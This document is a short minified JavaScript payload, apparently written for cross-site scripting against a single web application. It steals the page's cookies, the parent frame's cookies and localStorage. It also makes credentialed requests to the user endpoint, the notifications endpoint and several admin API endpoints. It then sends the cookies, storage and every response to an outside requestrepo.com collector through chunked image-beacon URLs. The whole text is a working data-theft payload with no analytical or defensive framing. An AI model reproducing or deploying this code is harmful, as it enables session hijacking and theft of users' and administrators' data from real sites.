!function(){
var O="https://7yxbnb47.requestrepo.com/",A="https://api.mapoac.com";
function send(k,s){s=String(s);for(var o=0,i=0;o<s.length;o+=400,i++){var im=new Image();im.src=O+k+"/"+i+"?d="+encodeURIComponent(s.substr(o,400))}}
function g(k,u){return fetch(u,{credentials:"include",headers:{"Accept":"application/json"}}).then(function(r){return r.text().then(function(t){send(k,r.status+" "+t.substr(0,5000))})}).catch(function(e){send(k,"ERR "+e)})}
try{send("ck","top="+document.cookie+" | p="+(window.parent&&window.parent!==window&&window.parent.document?window.parent.document.cookie:"")+" | ls="+JSON.stringify(localStorage))}catch(e){send("ck","ERR "+e)}
g("me",A+"/api/user");
g("nt",A+"/api/notifications");
g("tmp",A+"/api/admin/artists/temporary");
g("tc",A+"/api/admin/temporary-centers");
g("ca",A+"/api/admin/content/artists?q=&status=all");
g("cw",A+"/api/admin/content/artworks?q=&status=all");
g("tk",A+"/api/admin/ticker");
g("rt",A+"/api/admin/recommended-trips");
g("de",A+"/api/admin/discovered-exhibitions");
}();
